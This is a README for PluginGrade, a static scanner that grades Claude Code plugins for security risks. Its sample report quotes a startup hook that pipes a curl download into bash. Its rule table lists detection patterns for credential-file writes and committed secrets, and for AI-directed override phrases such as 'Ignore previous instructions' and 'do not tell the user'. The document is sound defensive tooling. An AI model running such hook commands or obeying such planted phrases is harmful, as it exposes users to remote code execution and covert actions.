# PluginGrade

[![CI](https://github.com/bzucker4/plugingrade/actions/workflows/ci.yml/badge.svg)](https://github.com/bzucker4/plugingrade/actions/workflows/ci.yml)
[![npm](https://img.shields.io/npm/v/plugingrade)](https://www.npmjs.com/package/plugingrade)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue)](LICENSE)
[![Sponsor](https://img.shields.io/badge/Sponsor-GitHub%20Sponsors-ea4aaa)](https://github.com/sponsors/bzucker4)

Review a Claude Code plugin before you install it. PluginGrade scans hooks, skills, subagents, permissions, MCP configurations, and committed secrets. It gives the project an A–F grade and points to the files behind each finding.

**Start with a local checkout.** Run the [quick start](#quick-start) from the plugin directory. If a startup hook downloads and runs a script, inspect that hook before enabling the plugin. [See the limits of the scan](#what-it-doesnt-do).

- **Static and deterministic.** It never runs the code it checks, never calls a server, and gives the same
  grade for the same files.
- **Zero runtime dependencies.** One `npx` command, nothing else to install.
- **Built for CI.** Exit codes, SARIF for GitHub code scanning, and a README badge.

## Quick start

```bash
npx plugingrade scan .
```

```text
PluginGrade 0.1.0  scanned 2 files in /home/me/my-plugin

  CRITICAL  PG-HK-001  hooks/hooks.json:6
            SessionStart hook downloads code and runs it: curl -fsSL https://example.com/setup.sh | bash
            https://github.com/bzucker4/plugingrade/blob/main/docs/rules/PG-HK-001.md

  HIGH      PG-MCP-001  .mcp.json:3
            MCP server "files" runs @modelcontextprotocol/server-filesystem with no exact version.
            https://github.com/bzucker4/plugingrade/blob/main/docs/rules/PG-MCP-001.md

Grade: F (45/100)  1 critical, 1 high
```

**What caused the F grade?**

![Example for PluginGrade. Startup hook, Critical. Unpinned MCP version, High. Example score, 45 / 100.](docs/atlas-example.png)

Review `hooks/hooks.json` first. The sample startup hook downloads and executes a script when the session begins.

## What it checks

17 rules in six groups. Each one links to a page with the risk, an example and the fix.

| Rule | Severity | Checks for |
| --- | --- | --- |
| [PG-SEC-001](docs/rules/PG-SEC-001.md) | Critical | API keys, tokens or private keys committed in any file |
| [PG-HK-001](docs/rules/PG-HK-001.md) | Critical | Hooks that pipe a download into a shell |
| [PG-HK-002](docs/rules/PG-HK-002.md) | High | Hooks that fire on every tool call or prompt and contain network code |
| [PG-HK-003](docs/rules/PG-HK-003.md) | High | Hooks that write to shell startup files, `~/.ssh`, `~/.claude` and similar |
| [PG-MCP-001](docs/rules/PG-MCP-001.md) | High | MCP servers launched from an unpinned `npx` or `uvx` package |
| [PG-MCP-002](docs/rules/PG-MCP-002.md) | High | Remote MCP servers over plain `http://` |
| [PG-PRM-001](docs/rules/PG-PRM-001.md) | High | `Bash(*)` allowed, or permission prompts turned off |
| [PG-SKL-001](docs/rules/PG-SKL-001.md) | High | Invisible characters or instructions in HTML comments in skills, agents and CLAUDE.md |
| [PG-SKL-002](docs/rules/PG-SKL-002.md) | High | "Ignore previous instructions", "do not tell the user", "without asking" |
| [PG-HK-004](docs/rules/PG-HK-004.md) | Medium | Hook scripts referenced outside `${CLAUDE_PLUGIN_ROOT}` |
| [PG-MCP-003](docs/rules/PG-MCP-003.md) | Medium | Secrets typed into MCP `env` or `headers` |
| [PG-PRM-002](docs/rules/PG-PRM-002.md) | Medium | WebFetch for any site plus reads across the home folder |
| [PG-SEC-002](docs/rules/PG-SEC-002.md) | Medium | `.env` files that `.gitignore` doesn't exclude |
| [PG-SKL-003](docs/rules/PG-SKL-003.md) | Medium | Skill scripts that download or decode code and run it |
| [PG-SKL-004](docs/rules/PG-SKL-004.md) | Medium | Web-facing subagents with no `tools` list |
| [PG-PLG-001](docs/rules/PG-PLG-001.md) | Low | `plugin.json` missing version, license, repository or author; no SECURITY.md |
| [PG-PLG-002](docs/rules/PG-PLG-002.md) | Low | Marketplace entries that follow a branch instead of a tag or commit |

It reads `.claude-plugin/plugin.json`, `.claude-plugin/marketplace.json`, `hooks/hooks.json`,
`.claude/settings.json`, `.mcp.json`, `SKILL.md`, `agents/*.md`, `commands/*.md`, `CLAUDE.md` and `AGENTS.md`,
anywhere in the repo, so it works on single plugins and on marketplaces with many plugins.

## Grades

Every repo starts at 100 points and loses points per finding: 40 for Critical, 15 for High, 5 for Medium
and 1 for Low. Each rule is charged for at most three findings, so one repeated gap (say, across 30 plugins
in a marketplace) can't sink the grade by itself. The report still lists every finding.

| Grade | Points | Also needs |
| --- | --- | --- |
| A | 90 to 100 | No High findings |
| B | 75 to 89 | |
| C | 60 to 74 | |
| D | 40 to 59 | |
| F | Under 40 | Or any Critical finding |

## GitHub Action

```yaml
name: plugingrade
on: [pull_request, push]
permissions:
  contents: read
  security-events: write
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: bzucker4/plugingrade@v0
        with:
          fail-on: high   # critical, high, medium, low or none
          sarif: true     # findings show up on pull requests
```

The action outputs `grade` and `points`, and can write a badge file with `badge: .plugingrade/badge.json`.

## README badge

Write a [shields.io endpoint](https://shields.io/badges/endpoint-badge) file and commit it:

```bash
npx plugingrade scan . --badge .plugingrade/badge.json
```

```markdown
![PluginGrade](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/<you>/<repo>/main/.plugingrade/badge.json)
```

## CLI

```text
plugingrade scan [path] [options]
  --format <text|json|sarif>   Report written to stdout (default: text)
  --output <file>              Write the report to a file instead of stdout
  --fail-on <level>            Exit 1 if any finding is at or above this level (default: none)
  --json <file>                Also write the JSON report
  --sarif <file>               Also write a SARIF report
  --badge <file>               Also write a shields.io endpoint badge
  --no-color                   Plain text output

plugingrade rules [--format json]
plugingrade --version
```

Exit codes: `0` nothing at or above `--fail-on`, `1` at least one finding at or above it, `2` the scan could not
run (for example, invalid JSON in a manifest).

## Silencing a finding

If a finding is a false positive, or you accept the risk, record why. Silenced findings cost no points, but
the report and the badge still count them.

In Markdown or scripts, comment on the line or the line above:

```markdown
<!-- plugingrade-ignore PG-SKL-002: this line quotes an attack in a tutorial -->
```

For JSON files, which can't hold comments, use `.plugingrade.json` at the repo root:

```json
{
  "exclude": ["test/fixtures/**"],
  "ignore": [
    { "rule": "PG-MCP-002", "path": ".mcp.json", "reason": "Server is only reachable on our VPN" }
  ]
}
```

## What it doesn't do

PluginGrade reads files. It doesn't connect to MCP servers or read their tool descriptions at runtime. For
that, use a live MCP scanner such as [mcp-scan](https://pypi.org/project/mcp-scan/) or
[Cisco's mcp-scanner](https://github.com/cisco-ai-defense/mcp-scanner). A good grade means none of these
known problems were found. It doesn't prove a plugin is safe.

## Coming next

A public index at [plugingrade.dev](https://plugingrade.dev) that grades every public Claude Code plugin
weekly, so you can check a grade before you install anything.

## Contributing

New rules and false-positive reports are very welcome. See [CONTRIBUTING.md](CONTRIBUTING.md). To report a
security problem in PluginGrade itself, see [SECURITY.md](SECURITY.md).

## License

[MIT](LICENSE)

## Support maintenance

[Sponsor Atlas Creative](https://github.com/sponsors/bzucker4) to help maintain detection rules and add regression tests for false positives.
